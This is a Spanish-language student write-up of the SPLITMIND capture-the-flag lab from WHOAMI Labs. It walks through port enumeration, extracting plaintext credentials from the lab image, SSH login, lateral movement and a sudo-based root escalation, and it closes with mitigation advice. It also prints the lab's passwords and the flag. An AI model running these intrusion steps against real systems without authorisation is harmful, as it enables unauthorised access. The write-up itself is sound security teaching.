# 🔐 Write-Up: Máquina SPLITMIND - WHOAMI Labs

## 📋 Datos Académicos

| Campo | Valor |
|-------|-------|
| **Facultad** | Ingeniería y Arquitectura |
| **Escuela** | Ingeniería de Sistemas |
| **Asignatura** | Seguridad Informática |
| **Docente** | Joyce Baldwin Huaman Laban |
| **Estudiante** | Leoncio Sánchez Cordova |
| **Ubicación** | Tarapoto, 2026 |

---

## 🎯 Datos del Laboratorio

| Campo | Valor |
|-------|-------|
| **Plataforma** | WHOAMI Labs |
| **Nombre** | SPLITMIND |
| **Dificultad** | ★★★☆☆ (Medio - 3 puntos) |
| **IP** | 172.17.0.2 |
| **Sistema Operativo** | Ubuntu 22.04.5 LTS |

---

## 🚀 Fase 1: Despliegue del Laboratorio

```bash
sudo bash startlab.sh splitmind-ctf.tar
```

**Salida:**
```
[*] Cargando imagen desde splitmind-ctf.tar ...
[+] Imagen cargada exitosamente
[*] Iniciando laboratorio ...
[✓] Laboratorio desplegado correctamente.

LAB: SPLITMIND
DIFICULTAD: ★★★☆☆ medio (3 puntos)
IP del laboratorio: 172.17.0.2
```

---

## 🔍 Fase 2: Enumeración de Puertos

### Escaneo rápido de todos los puertos

```bash
sudo nmap -sS -p- --min-rate 5000 -T4 172.17.0.2 -oN puertos_abiertos.txt
```

**Resultado:**
```
PORT    STATE    SERVICE
21/tcp  open     ftp
22/tcp  open     ssh
80/tcp  open     http
111/tcp open     rpcbind
139/tcp open     netbios-ssn
445/tcp open     microsoft-ds
```

### Escaneo detallado de versiones y scripts

```bash
sudo nmap -sV -sC -p 21,22,80,111,139,445 172.17.0.2
```

**Resultado:**
```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 3.0.5
22/tcp  open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
80/tcp  open  http        Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Dr. Henry Jekyll - Medical Research
111/tcp open  rpcbind     2-4 (RPC #100000)
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
NetBIOS name: SPLITMIND-CTF
```

### Análisis del servidor web (Puerto 80)

El sitio web muestra información sobre el **Dr. Henry Jekyll** (tema: Jekyll & Hyde).

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

**Resultado:** Solo `index.html` accesible. No se encontraron directorios ocultos.

### Análisis de SMB (Puertos 139/445)

```bash
smbmap -H 172.17.0.2
```

**Resultado:** Acceso denegado sin credenciales.

### Análisis de FTP (Puerto 21)

```bash
ftp 172.17.0.2
# Usuario: anonymous
```

**Resultado:** Login incorrecto. Acceso anónimo deshabilitado.

---

## 🔑 Fase 3: Descubrimiento de Credenciales

El laboratorio se despliega desde un archivo `.tar`. Extrajimos las cadenas de texto:

```bash
strings ~/Downloads/splitmind-ctf.tar | grep -oP 'echo \\"[a-zA-Z]+:[a-zA-Z0-9]+\\"' | sort -u | while read line; do
    cred=$(echo $line | grep -oP '[a-zA-Z]+:[a-zA-Z0-9]+')
    user=$(echo $cred | cut -d: -f1)
    pass=$(echo $cred | cut -d: -f2)
    echo "  Usuario: $user  |  Password: $pass"
done
```

**¡Credenciales descubiertas!**

| Usuario | Contraseña        |
|---------|-------------------|
| jekyll  | nessa             |
| hyde    | EvilNature1888    |
| root    | toor              |

---

## 💻 Fase 4: Acceso Inicial (Usuario jekyll)

```bash
ssh jekyll@172.17.0.2
# Password: nessa
```

**Acceso conseguido:**
```
Welcome to Ubuntu 22.04.5 LTS
jekyll@splitmind-ctf:~$
```

### Verificación de privilegios de jekyll

```bash
sudo -l
```

**Resultado:** jekyll NO tiene privilegios sudo.

---

## 📈 Fase 5: Movimiento Lateral (Usuario hyde)

```bash
su hyde
# Password: EvilNature1888
```

**Cambio exitoso a hyde:**
```
hyde@splitmind-ctf:/home/jekyll$
```

### Verificación de privilegios de hyde

```bash
sudo -l
```

**¡Resultado crítico!**
```
User hyde may run the following commands on splitmind-ctf:
    (ALL) NOPASSWD: /bin/bash
```

### Búsqueda de binarios SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

**Resultado:** Solo binarios estándar del sistema. Nada explotable.

### Búsqueda de capabilities

```bash
getcap -r / 2>/dev/null
```

**Resultado:** Solo `/usr/bin/ping cap_net_raw=ep`. Nada útil.

---

## 👑 Fase 6: Escalada a Root

### Ruta 1: Abusando de sudo (Ruta planeada)

```bash
sudo /bin/bash
```

**¡Root conseguido!**

### Ruta 2: Usando credenciales de root (Ruta alternativa)

```bash
su root
# Password: toor
```

**¡También funciona!**

```
root@splitmind-ctf:/home/jekyll#
```

---

## 🏁 Fase 7: Captura de la Flag

```bash
cat /root/flag.txt
```

**¡FLAG ENCONTRADA!**
```
FLAG{Mr_Hyde_Has_No_Conscience_1888}
```

### Búsqueda de archivos de flag

```bash
find / -name "*flag*" -type f 2>/dev/null
```

**Resultado:**
```
/root/flag.txt
```

---

## 📊 Diagrama del Ataque

```
┌─────────────────────────────────────────────────────────────┐
│  FASE 1: Despliegue                                         │
│  sudo bash startlab.sh splitmind-ctf.tar                    │
│  → IP: 172.17.0.2                                           │
└────────────────────────┬────────────────────────────────────┘
                         ▼
┌─────────────────────────────────────────────────────────────┐
│  FASE 2: Enumeración                                        │
│  nmap → Puertos: 21,22,80,111,139,445                       │
│  → FTP cerrado, HTTP sin rutas, SMB sin acceso anónimo      │
└────────────────────────┬────────────────────────────────────┘
                         ▼
┌─────────────────────────────────────────────────────────────┐
│  FASE 3: Descubrimiento de credenciales                      │
│  strings splitmind-ctf.tar | grep credenciales               │
│  → jekyll:nessa  |  hyde:EvilNature1888  |  root:toor      │
└────────────────────────┬────────────────────────────────────┘
                         ▼
┌─────────────────────────────────────────────────────────────┐
│  FASE 4: Acceso inicial                                     │
│  ssh jekyll@172.17.0.2  (password: nessa)                  │
│  → Shell como jekyll                                        │
└────────────────────────┬────────────────────────────────────┘
                         ▼
┌─────────────────────────────────────────────────────────────┐
│  FASE 5: Movimiento lateral                                 │
│  su hyde  (password: EvilNature1888)                       │
│  → Shell como hyde                                          │
│  → sudo -l: (ALL) NOPASSWD: /bin/bash                       │
└────────────────────────┬────────────────────────────────────┘
                         ▼
┌─────────────────────────────────────────────────────────────┐
│  FASE 6: Escalada a root                                    │
│  sudo /bin/bash  (o su root con password: toor)            │
│  → ¡ROOT!                                                   │
└────────────────────────┬────────────────────────────────────┘
                         ▼
┌─────────────────────────────────────────────────────────────┐
│  FASE 7: Flag                                               │
│  cat /root/flag.txt                                         │
│  → FLAG{Mr_Hyde_Has_No_Conscience_1888}                    │
└─────────────────────────────────────────────────────────────┘
```

---

## 🔒 Vulnerabilidades Explotadas

| # | Vulnerabilidad | Descripción |
|---|----------------|-------------|
| 1 | **Credenciales en archivo de despliegue** | El archivo `.tar` contenía credenciales en texto plano |
| 2 | **Contraseñas débiles** | Contraseñas simples y predecibles (`nessa`, `toor`) |
| 3 | **Sudo mal configurado** | El usuario `hyde` puede ejecutar `/bin/bash` como root sin contraseña |
| 4 | **Falta de separación de privilegios** | Un usuario secundario tiene acceso root completo |

---

## 🛡️ Medidas de Mitigación

| # | Recomendación |
|---|---------------|
| 1 | No incluir credenciales en archivos de despliegue o scripts |
| 2 | Usar contraseñas robustas y políticas de complejidad |
| 3 | Configurar `sudo` con privilegios mínimos necesarios (principio de menor privilegio) |
| 4 | Implementar autenticación de dos factores para SSH |
| 5 | Auditar permisos `sudo` periódicamente con `sudo -l` |
| 6 | Eliminar cuentas innecesarias o deshabilitar el acceso shell |
| 7 | Usar `visudo` para restringir comandos específicos, no `/bin/bash` completo |

---

## 🧠 Lecciones Aprendidas

1. **Siempre examinar los archivos de despliegue:** Los CTFs y entornos reales a menudo dejan credenciales en scripts, backups o archivos de configuración.

2. **El movimiento lateral es clave:** Aunque `jekyll` no tenía privilegios, moverse a `hyde` abrió la puerta a root.

3. **`sudo -l` es el primer comando post-explotación:** Un simple chequeo reveló la ruta más rápida a root.

4. **Tener múltiples rutas de escalada:** Conocer tanto `sudo /bin/bash` como `su root` garantiza el éxito si una ruta falla.

---

## 📚 Herramientas Utilizadas

| Herramienta | Uso |
|-------------|-----|
| Nmap | Escaneo de puertos |
| Gobuster | Fuzzing de directorios web |
| Strings | Extracción de texto de binarios |
| SSH | Conexión remota |
| SU | Cambio de usuario |
| SUDO | Ejecución de comandos como root |

---

## 📝 Conclusión

SPLITMIND es un laboratorio de dificultad media que demuestra cómo una mala configuración de permisos `sudo`, combinada con credenciales expuestas en archivos de despliegue, puede comprometer completamente un sistema.

La temática del **Dr. Jekyll y Mr. Hyde** refleja perfectamente la dualidad de la seguridad: un usuario aparentemente inofensivo (`jekyll`) puede transformarse en una amenaza total (`hyde`) cuando los controles de acceso no están correctamente implementados.

---

## ✅ Flag Final

```
FLAG{Mr_Hyde_Has_No_Conscience_1888}
```

---

> **"El hombre no es uno, sino dos."** - Dr. Henry Jekyll

---

*Write-up realizado por **Leoncio Sánchez Cordova** - Seguridad Informática - 2026*
